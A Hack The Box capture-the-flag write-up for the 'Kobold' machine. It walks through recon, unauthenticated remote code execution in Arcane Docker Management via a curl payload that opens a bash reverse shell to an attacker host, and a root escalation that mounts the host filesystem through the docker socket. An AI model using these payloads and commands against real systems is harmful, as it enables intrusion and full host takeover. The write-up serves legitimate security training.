
# Hack The Box — Kobold Write-Up
![](images/1.png)

**Machine:** Kobold  
**Platform:** Hack The Box  
**Category:** Miscellaneous  
**Architecture:** Linux  
**Initial Access:** CVE-2026-23520 — Unauthenticated RCE  
**Privilege Escalation:** Docker Socket Abuse  
**Solver:** @Tomat0Buster

---

## 1. Reconnaissance and Web Enumeration

I began by scanning the target to identify exposed services and determine which ports were available for further investigation.

### Nmap Scan

**Attacker machine:**

```bash
iamwhoiam@stp369:~$ nmap -sC -sV <TARGET_IP>
```

The scan identified the following services:

| Port | Service | Description |
|---|---|---|
| 22 | SSH | OpenSSH |
| 80 | HTTP | Web server |
| 443 | HTTPS | Secure web server |

The web server was associated with the hostname `kobold.htb`. I added the hostname to my local hosts file so that I could access the website by its domain name.

```bash
iamwhoiam@stp369:~$ echo "<TARGET_IP> kobold.htb" | sudo tee -a /etc/hosts
```

### Virtual Host Discovery

Next, I performed virtual host enumeration to look for additional web applications hosted on the same target.

```bash
iamwhoiam@stp369:~$ gobuster vhost -u https://kobold.htb \
-w bitquark-subdomains-top100000.txt \
--append-domain --no-tls-validation
```

The scan identified two interesting subdomains:

```text
mcp.kobold.htb
bin.kobold.htb
```

I added both entries to `/etc/hosts`:

```bash
iamwhoiam@stp369:~$ echo "<TARGET_IP> mcp.kobold.htb bin.kobold.htb" | sudo tee -a /etc/hosts
```

### Website Analysis

After visiting both subdomains, I identified their respective applications:

- **bin.kobold.htb:** A PrivateBin instance used for sharing text securely.
- **mcp.kobold.htb:** An Arcane Docker Management interface exposing an MCP API.

Inspecting the MCP application's page source revealed that it was running **Arcane Docker Management v1.13.0**.

This version information became important during vulnerability research.

---

## 2. Vulnerability Identification

With the application and version identified, I searched for publicly documented vulnerabilities affecting Arcane Docker Management.

The investigation led to **CVE-2026-23520**, which affects Arcane Docker Management versions up to and including 1.13.0.

The vulnerable endpoint is:

```text
/api/mcp/connect
```

The issue involves insufficient authentication and validation when processing the `serverConfig` parameter.

The endpoint accepts a JSON configuration containing a command and its arguments. In the vulnerable implementation, attacker-controlled values can result in commands being executed by the server.

| Detail | Information |
|---|---|
| Vulnerability | CVE-2026-23520 |
| Application | Arcane Docker Management |
| Affected version | 1.13.0 and earlier |
| Endpoint | `/api/mcp/connect` |
| Impact | Unauthenticated Remote Code Execution |

This provided a potential route to initial access without requiring valid application credentials.

---

## 3. Initial Access — Reverse Shell Through CVE-2026-23520

After identifying the vulnerable endpoint, I prepared a reverse-shell connection.

### Step 1: Start a Listener

I opened a terminal on my attacking machine and started Netcat on port `4444`.

**Attacker machine — Terminal 1:**

```bash
iamwhoiam@stp369:~$ ncat -lvnp 4444
```

The listener waited for an incoming connection.

### Step 2: Trigger the Vulnerable Endpoint

In another terminal, I sent a POST request to the MCP endpoint.

The JSON body instructed the server to execute Bash with a reverse-shell command pointing back to my attacking machine.

**Attacker machine — Terminal 2:**

```bash
iamwhoiam@stp369:~$ curl -k -X POST https://mcp.kobold.htb/api/mcp/connect \
-H "Content-Type: application/json" \
-d '{"serverId":"shell1","serverConfig":{"command":"bash","args":["-c","bash -i >& /dev/tcp/<ATTACKER_IP>/4444 0>&1"],"env":{}}}'
```

The request triggered command execution on the vulnerable server.

### Step 3: Receive the Shell

Switching back to the listener, I received a connection from the target.

The shell provided access as the local user `ben`.

```text
ben@kobold:~$
```

I verified the current account and its permissions:

```bash
ben@kobold:~$ id
```

Output:

```text
uid=1001(ben) gid=1001(ben) groups=1001(ben)
```

This confirmed that the initial access was successful.

### Step 4: Upgrade the Reverse Shell

The initial reverse shell was limited and did not provide a fully interactive terminal. I upgraded it to a PTY.

First, I spawned Bash through Python:

```bash
ben@kobold:~$ python3 -c 'import pty; pty.spawn("/bin/bash")'
```

Next, I suspended the current session using `Ctrl+Z`.

Back on my attacking terminal, I configured the terminal and resumed the listener:

```bash
iamwhoiam@stp369:~$ stty raw -echo; fg
```

Finally, I configured the terminal type inside the target shell:

```bash
ben@kobold:~$ export TERM=xterm
```

The shell was now more convenient to use for further enumeration.

**Why these commands are useful:**

- `pty.spawn()` creates a pseudo-terminal for the remote shell.
- `stty raw -echo` changes local terminal handling so interactive input works correctly.
- `fg` resumes the suspended Netcat session.
- `export TERM=xterm` helps terminal-based applications display correctly.

---

## 4. Retrieving the User Flag

With a working shell as `ben`, I checked the user's home directory for the first flag.

```bash
ben@kobold:~$ cat user.txt
```

The user flag was successfully retrieved.

```text
HTB{REDACTED}
```

---

## 5. Privilege Escalation — Docker Socket Abuse

After obtaining user access, I started enumerating the machine for possible privilege-escalation paths.

One interesting discovery was that Docker was installed and running.

### Step 1: Check Docker Access

I attempted to list the running containers:

```bash
ben@kobold:~$ docker ps
```

However, the command returned a permission error when trying to access:

```text
/var/run/docker.sock
```

This indicated that the current user did not initially have permission to communicate with the Docker daemon.

### Step 2: Switch to the Docker Group

I then tested whether the current session could switch to the `docker` group using `newgrp`.

```bash
ben@kobold:~$ newgrp docker
```

After switching groups, I tried listing the containers again:

```bash
ben@kobold:~$ docker ps
```

This time, the command succeeded.

The output showed a running PrivateBin container:

```text
CONTAINER ID   IMAGE                              COMMAND                 STATUS
4c49dd7bb727   privatebin/nginx-fpm-alpine:2.0.2  "/etc/init.d/rc.local"  Up 2 hours
```

This was a significant finding because access to the Docker daemon can provide a direct path to host-level privileges.

### Step 3: Mount the Host Filesystem

The PrivateBin image was already available locally. I used it to create a new container running as root and mounted the host's root filesystem inside the container at `/mnt`.

```bash
ben@kobold:~$ docker run --rm -it -u 0 \
--entrypoint sh \
-v /:/mnt \
privatebin/nginx-fpm-alpine:2.0.2
```

The command opened a shell inside the newly created container.

The host filesystem was now accessible through `/mnt`.

### Step 4: Enter the Host Filesystem Using chroot

From inside the container, I used `chroot` to switch the root directory to the mounted host filesystem.

```bash
/ # chroot /mnt sh
```

I then verified the current identity:

```bash
# id
```

Output:

```text
uid=0(root) gid=0(root) groups=0(root)
```

This confirmed that I had obtained root access to the host environment.

**Why Docker Socket Access Is Dangerous**

A user who can control the Docker daemon can often create privileged containers, mount host directories, and access sensitive files. Therefore, access to the Docker socket should be treated as highly privileged — effectively equivalent to root access in many configurations.

---

## 6. Retrieving the Root Flag

With root access established, I moved to the root user's home directory.

```bash
# cd /root
# ls
```

The directory contained the final flag:

```text
root.txt
```
![](images/2.png)

I retrieved it using:

```bash
# cat root.txt
```

```text
HTB{REDACTED}
```

The machine was successfully compromised, completing the attack chain from unauthenticated remote code execution to root access.

---

## 7. Attack Path Summary

| Stage | Technique |
|---|---|
| Reconnaissance | Nmap service enumeration |
| Web discovery | Gobuster virtual host enumeration |
| Application discovery | Arcane Docker Management and PrivateBin |
| Vulnerability research | CVE-2026-23520 |
| Initial access | Unauthenticated RCE through MCP API |
| Shell access | Reverse shell as `ben` |
| User flag | Read `user.txt` |
| Privilege escalation | Docker group and Docker socket access |
| Host access | Host filesystem mounted inside a container |
| Root flag | `chroot` into the host filesystem |

## 8. Lessons Learned

This machine demonstrates several important security concepts:

1. **Virtual host enumeration:** Additional applications may be exposed through subdomains that are not immediately visible from the primary website.
2. **API security:** Unauthenticated endpoints that execute user-controlled commands can lead directly to remote code execution.
3. **Version identification:** Application version information can help identify relevant publicly documented vulnerabilities.
4. **Reverse shells:** A successful command-injection vulnerability can provide an initial foothold on a remote system.
5. **Docker security:** Membership in the Docker group or access to the Docker socket can expose the host to privilege escalation.
6. **Container isolation:** Containers should not be treated as a security boundary when users can control the Docker daemon or mount host directories.

**Disclaimer:** This write-up is intended for educational purposes and authorized penetration-testing environments such as Hack The Box. Never attempt these techniques against systems without explicit authorization.
